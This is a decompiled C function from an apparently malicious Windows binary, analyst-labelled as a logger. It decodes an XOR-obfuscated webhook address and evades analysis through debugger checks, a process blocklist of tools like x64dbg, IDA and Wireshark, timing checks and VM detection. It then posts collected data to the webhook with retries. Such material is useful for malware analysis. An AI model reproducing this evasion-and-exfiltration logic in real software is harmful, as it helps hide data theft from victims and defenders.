/* logger_antidebug_and_exfil @ 0x1400F7DD0  size 0x516 */
_BOOL8 __fastcall logger_antidebug_and_exfil(int a1, int a2, int a3, __int64 a4, __int64 a5)
{
    const char * v9;
    unsigned __int64 v10;
    __int64 * v11;
    __int64 v12;
    unsigned __int64 v13;
    unsigned __int64 v14;
    unsigned __int64 v15;
    __int64 v16;
    unsigned __int64 v17;
    unsigned __int64 v18;
    __int128 * v19;
    __int128 * v20;
    char v21;
    __int128 * v22;
    HANDLE Toolhelp32Snapshot;
    void * v24;
    BOOL v25;
    DWORD TickCount;
    int i;
    int v28;
    bool v29;
    _QWORD * v31;
    unsigned __int8 v32;
    _QWORD v33[12]; /* BYREF */
    __int128 v34; /* BYREF */
    __int128 v35;
    __int128 v36; /* BYREF */
    unsigned __int64 v37;
    __int64 v38;
    __int64 v39; /* BYREF */
    _OWORD v40[2]; /* BYREF */
    _OWORD v41[2]; /* BYREF */
    int v42;
    int v43;
    _QWORD v44[2]; /* BYREF */
    __int64 v45; /* BYREF */
    char v46[24]; /* BYREF */
    __int64 * v47;
    __int64 * v48;
    _QWORD * v49;
    unsigned __int64 * v50;
    int * v51;
    unsigned __int64 v52;
    int v53;
    void ** v54; /* BYREF */
    char * v55[4]; /* BYREF */
    PROCESSENTRY32 pe; // [rsp+260h] [rbp+160h] BYREF
    v39 = sub_14025D5B0() / 10000000;
    sub_140275500(v41, &v39);
    sub_14029B620(v44, 0, 248);
    sub_1401108E0(v44);
    *(_QWORD *)&v34 = v41;
    v9 = "%Y-%m-%d %H:%M:%S";
    *((_QWORD *)&v34 + 1) = "%Y-%m-%d %H:%M:%S";
    *(_QWORD *)&v35 = "%Y-%m-%d %H:%M:%S";
    do
    ++v9;
    while ( *v9 );
    *(_QWORD *)&v35 = v9;
    sub_14010F200(&v45, &v34);
    v40[1] = _mm_load_si128((const __m128i *)&xmmword_141B3BED0);
    LOBYTE(v40[0]) = 0;
    if ( (v53 & 0x22) != 2 )
    {
        v10 = *v50;
        if ( *v50 )
        {
            v11 = v48;
            v12 = *v48;
            if ( v10 < v52 )
            v10 = v52;
            v13 = v10 - v12;
            goto LABEL_11;
        }
    }
    if ( (v53 & 4) == 0 && *v49 )
    {
        v11 = v47;
        v12 = *v47;
        v13 = *v49 + *v51 - *v47;
    LABEL_11:
        if ( v12 )
        sub_140017C10((unsigned __int64 *)v40, *v11, v13);
    }
    logger_build_webhook_embed((unsigned int)v55, a1, a2, a3, (__int64)v40, a4, a5);
    std_string_assign((unsigned __int64 *)&v34, (__int64)&unk_141B37100, 0x79u);
    v17 = v35;
    if ( (_QWORD)v35 )
    {
        v18 = *((_QWORD *)&v35 + 1);
        v19 = (__int128 *)v34;
        while ( 1 )
        {
            v20 = &v34;
            if ( v18 > 0xF )
            v20 = v19;
            v21 = *((_BYTE *)v20 + v16) ^ byte_141B39A80[v16 & 0xF];
            if ( v14 >= v15 )
            {
                sub_140069EC0((unsigned __int64 *)&v36, 1u, v32, v21);
            }
            else
            {
                v37 = v14 + 1;
                v22 = &v36;
                if ( v15 > 0xF )
                v22 = (__int128 *)v36;
                *((_BYTE *)v22 + v14) = v21;
                *((_BYTE *)v22 + v14 + 1) = 0;
            }
            if ( ++v16 >= v17 )
            break;
            v15 = v38;
            v14 = v37;
        }
    }
    if ( IsDebuggerPresent() )
    goto LABEL_44;
    v33[0] = "OllyDbg.exe";
    v33[1] = "x32dbg.exe";
    v33[2] = "x64dbg.exe";
    v33[3] = "WinDbg.exe";
    v33[4] = "IDA.exe";
    v33[5] = "IDAx64.exe";
    v33[6] = "Fiddler.exe";
    v33[7] = "WireShark.exe";
    v33[8] = "Cheat Engine.exe";
    v33[9] = "ProcessHacker.exe";
    v33[10] = "SoftICE.exe";
    v33[11] = "HTTPDebugger.exe";
    Toolhelp32Snapshot = CreateToolhelp32Snapshot(2u, 0);
    v24 = Toolhelp32Snapshot;
    if ( Toolhelp32Snapshot != (HANDLE)-1LL )
    {
        pe.dwSize = 304;
        v25 = Process32First(Toolhelp32Snapshot, &pe);
    LABEL_27:
        if ( v25 )
        {
            v31 = v33;
            while ( (unsigned int)sub_1402742E0(pe.szExeFile, *v31) )
            {
                if ( ++v31 == (_QWORD *)&v34 )
                {
                    v25 = Process32Next(v24, &pe);
                    goto LABEL_27;
                }
            }
            CloseHandle(v24);
            goto LABEL_44;
        }
        CloseHandle(v24);
    }
    if ( (TickCount = GetTickCount(), dword_141D32364) && TickCount - dword_141D32364 < 0x7530
    || (dword_141D32364 = TickCount, detect_vm_via_registry()) )
    {
    LABEL_44:
        goto LABEL_38;
    }
    for ( i = 0; i < 5; ++i )
    {
        v28 = logger_http_post_webhook(&v36, v55);
        if ( v28 )
        break;
        if ( (unsigned int)i < 4 )
        Sleep(1000 << i);
    }
    v29 = v28 == 1;
LABEL_38:
    *(_QWORD *)((char *)v44 + *(int *)(v44[0] + 4LL)) = &std::basic_stringstream<char,std::char_traits<char>,std::allocator<char>>::`vftable';
    *(int *)((char *)&v43 + *(int *)(v44[0] + 4LL)) = *(_DWORD *)(v44[0] + 4LL) - 152;
    sub_1400C6DD0((__int64)v46);
    *(_QWORD *)((char *)v44 + *(int *)(v44[0] + 4LL)) = &std::iostream::`vftable';
    *(int *)((char *)&v43 + *(int *)(v44[0] + 4LL)) = *(_DWORD *)(v44[0] + 4LL) - 32;
    *(_QWORD *)&v46[*(int *)(v45 + 4) - 8] = &std::ostream::`vftable';
    *(_DWORD *)((char *)&v44[1] + *(int *)(v45 + 4) + 4) = *(_DWORD *)(v45 + 4) - 16;
    *(_QWORD *)((char *)v44 + *(int *)(v44[0] + 4LL)) = &std::istream::`vftable';
    *(int *)((char *)&v43 + *(int *)(v44[0] + 4LL)) = *(_DWORD *)(v44[0] + 4LL) - 24;
    v54 = &std::ios_base::`vftable';
    sub_14025FAA0(&v54);
    return v29;
}
